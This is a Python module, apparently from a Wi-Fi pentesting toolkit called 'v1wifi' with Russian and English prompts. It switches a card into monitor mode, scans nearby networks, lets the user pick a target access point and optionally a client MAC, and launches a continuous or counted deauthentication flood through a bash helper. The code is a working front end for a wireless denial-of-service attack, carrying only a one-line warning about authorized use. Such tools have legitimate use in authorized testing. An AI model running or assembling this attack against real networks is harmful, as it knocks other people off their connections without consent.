"""Модуль проверки устойчивости Wi-Fi подключений с автосканом и выбором сети по номеру."""

from __future__ import annotations

from v1wifi.core import (
    WifiNetwork,
    choose_target_network,
    ensure_monitor_interface,
    is_valid_channel,
    load_config,
    parse_int_in_range,
    prompt_with_default,
    run_bash,
)
from v1wifi.i18n import pick
from v1wifi.oui import lookup_vendor
from v1wifi.ui import YELLOW, print_gradient_banner, style

BANNER = r'''
██╗░░░██╗░░███╗░░░██╗░░░░░░░██╗██╗███████╗██╗░░░░░░██████╗░███████╗░█████╗░██╗░░░██╗████████╗██╗░░██╗
██║░░░██║░████║░░░██║░░██╗░░██║██║██╔════╝██║░░░░░░██╔══██╗██╔════╝██╔══██╗██║░░░██║╚══██╔══╝██║░░██║
╚██╗░██╔╝██╔██║░░░╚██╗████╗██╔╝██║█████╗░░██║█████╗██║░░██║█████╗░░███████║██║░░░██║░░░██║░░░███████║
░╚████╔╝░╚═╝██║░░░░████╔═████║░██║██╔══╝░░██║╚════╝██║░░██║██╔══╝░░██╔══██║██║░░░██║░░░██║░░░██╔══██║
░░╚██╔╝░░███████╗░░╚██╔╝░╚██╔╝░██║██║░░░░░██║░░░░░░██████╔╝███████╗██║░░██║╚██████╔╝░░░██║░░░██║░░██║
░░░╚═╝░░░╚══════╝░░░╚═╝░░░╚═╝░░╚═╝╚═╝░░░░░╚═╝░░░░░░╚═════╝░╚══════╝╚═╝░░╚═╝░╚═════╝░░░░╚═╝░░░╚═╝░░╚═╝
'''


def _choose_client_mac(network: WifiNetwork, default_client: str = "") -> str:
    """Позволяет выбрать подключённого клиента по номеру или отправить broadcast deauth."""
    if not network.clients:
        return default_client

    print(pick(
        f"\nКлиенты, обнаруженные в сети {network.essid} ({network.bssid}):",
        f"\nClients detected on {network.essid} ({network.bssid}):",
    ))
    print(f"  [0] {pick('Все клиенты (broadcast)', 'All clients (broadcast)')}")
    for idx, client in enumerate(network.clients, start=1):
        vendor = lookup_vendor(client.mac, max_len=18)
        print(f"  [{idx}] {client.mac} ({vendor}, PWR={client.power}, PKTS={client.packets})")

    while True:
        raw = prompt_with_default(pick("Выберите номер клиента", "Select client number"), "0")
        if raw == "0":
            return ""
        idx = parse_int_in_range(raw, 1, len(network.clients))
        if idx is not None:
            return network.clients[idx - 1].mac
        print(pick(f"[!] Укажите число от 0 до {len(network.clients)}.", f"[!] Enter a number from 0 to {len(network.clients)}."))


def main() -> None:
    """Автоматически включает monitor, сканирует сети и даёт выбрать цель по номеру."""
    print_gradient_banner(BANNER, pick(
        "Проверка устойчивости клиентских подключений (Deauth)",
        "Client Connection Resilience Check (Deauth)",
    ))
    print(style(pick(
        "[!] Используйте данный режим только для тестирования собственных сетей.\n",
        "[!] Use this mode only for testing your own authorized networks.\n",
    ), YELLOW))
    config = load_config()

    iface = ensure_monitor_interface(config)
    if not iface:
        return

    network = choose_target_network(iface, allow_all=False, allow_manual=True)
    if network is None:
        return

    channel = network.channel
    while not is_valid_channel(channel):
        channel = prompt_with_default(
            pick("Канал не определился автоматически, введите канал (1-14 или 32-177)", "Channel unknown, enter channel (1-14 or 32-177)"),
            str(config.get("default_channel", "1")),
        )

    client_mac = _choose_client_mac(network, str(config.get("default_client_mac", "")))

    default_count = str(config.get("deauth_packet_count", 0))
    while True:
        raw_count = prompt_with_default(
            pick("Количество пакетов деаутентификации (0 — непрерывно до Ctrl+C)", "Deauth packet count (0 — continuous until Ctrl+C)"),
            default_count,
        )
        parsed_count = parse_int_in_range(raw_count, 0, 100000)
        if parsed_count is not None:
            break
        print(pick("[!] Введите целое число от 0 до 100000.", "[!] Enter an integer from 0 to 100000."))

    print(pick(
        f"\n[+] Цель: {network.essid} ({network.bssid}), канал {channel}, интерфейс {iface}",
        f"\n[+] Target: {network.essid} ({network.bssid}), channel {channel}, interface {iface}",
    ))
    args = [network.bssid, iface, channel, str(parsed_count)]
    if client_mac:
        args.append(client_mac)

    run_bash("deauth", *args)


if __name__ == "__main__":
    main()
